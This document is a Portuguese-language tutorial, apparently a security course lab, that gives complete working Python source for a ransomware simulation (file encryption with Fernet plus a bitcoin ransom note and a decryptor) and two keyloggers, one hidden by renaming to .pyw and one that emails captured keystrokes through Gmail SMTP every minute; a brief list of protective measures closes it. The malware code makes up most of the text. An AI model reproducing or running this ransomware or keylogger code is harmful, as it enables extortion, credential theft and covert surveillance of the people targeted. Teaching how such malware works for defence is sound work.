# Ransomware (Simulação Educacional)

## 1. Criar hierarquia de pastas

```text
MALWARE/
├── test_files/
│   ├── senhas.txt
│   └── dados_confidenciais.txt
└── ransoware.py
```

---

## 2. Adicionar arquivos com os dados

### `senhas.txt` (Arquivo de senhas da vítima)
```text
senha1: DIO_2025@hackers!@#
```

### `dados_confidenciais.txt` (Arquivo de dados da vítima)
```text
Antonio P McTetas
a.tetas@gmail.com
(15)9233-1294
```

### `ransoware.py` (Código para criptografar os arquivos da vítima)
```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar 
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista 

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

---

## 3. Executar o ataque no terminal

```bash
python .\ransoware.py
```

Após a execução, os dados serão criptografados e serão gerados os arquivos `chave.key` e `LEIA ISSO.txt`:

```text
MALWARE/
├── test_files/
│   ├── senhas.txt
│   └── dados_confidenciais.txt
├── ransoware.py
├── chave.key
└── LEIA ISSO.txt
```

### `chave.key` (Chave para descriptografar)
```text
6TDSONObPIeLvKlaP6hF_bYqDMsdLclOk7FObdOrm90=
```

### `LEIA ISSO.txt` (Mensagem de resgate gerada)
```text
Seus arquivos foram criptografados!
Envia 1 bitcoin para o endereço X e envie o comprovante!
Depois disso, enviaremos a chave para você recuperar seus dados!
```

---

## 4. Adicionar o arquivo `descriptografar.py`

```text
MALWARE/
├── test_files/
│   ├── senhas.txt
│   └── dados_confidenciais.txt
├── ransoware.py
├── chave.key
├── descriptografar.py
└── LEIA ISSO.txt
```

### `descriptografar.py` (Código para descriptografar os arquivos)
```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista 

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

### Rodar arquivo no terminal (Descriptografa usando a `chave.key`)
```bash
python .\descriptografar.py
```

---
---

# Keylogger

## 1. Instalar a biblioteca `pynput`

```bash
pip install pynput
```

## 2. Criar hierarquia de pastas

```text
KEYLOGGER/
└── keylogger.py
```

### `keylogger.py` (Código para capturar as teclas digitadas)
```python
from pynput import keyboard 

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try: 
        # Se for uma tecla "normal" (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass 
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

---

## 3. Executar e ocultar o Keylogger

### Rodar arquivo no terminal (Inicia a captação de teclas)
```bash
python .\keylogger.py
```

### Deixar o Keylogger invisível (Renomear `.py` para `.pyw`)
```bash
ren .\keylogger.py .\keylogger.pyw
```

---

## 4. Enviar os dados capturados por e-mail

```text
KEYLOGGER/
├── keylogger.py
└── keylogger_email.py
```

### `keylogger_email.py` (Envia os logs por e-mail a cada 60 segundos)
```python
from pynput import keyboard 
import smtplib
from email.mime.text import MIMEText
from threading import Timer 

log = ""

# CONFIGURAÇÕES DE E-MAIL 
EMAIL_ORIGEM = "seu_email"
EMAIL_DESTINO = "seu_email"
SENHA_EMAIL = "senha gerada pelo google pass"

def enviar_email():
    global log 
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO 
        
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char 
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```

### Iniciar arquivo `keylogger_email.py`
```bash
python .\keylogger_email.py
```

---

# Medidas de Proteção

* Manter as pessoas informadas sobre os ataques e como evitá-los;
* Manter o sistema operacional e softwares sempre atualizados;
* Evitar o download de programas e anexos suspeitos;
* Utilizar contas de usuário padrão no dia a dia (evitar conta administrador);
* Realizar backups offline periódicos dos dados;
* Aplicar controle de acesso restrito às pastas sensíveis;
* Utilizar cofres para gerenciar senhas;
* Habilitar a autenticação em duas etapas (2FA).
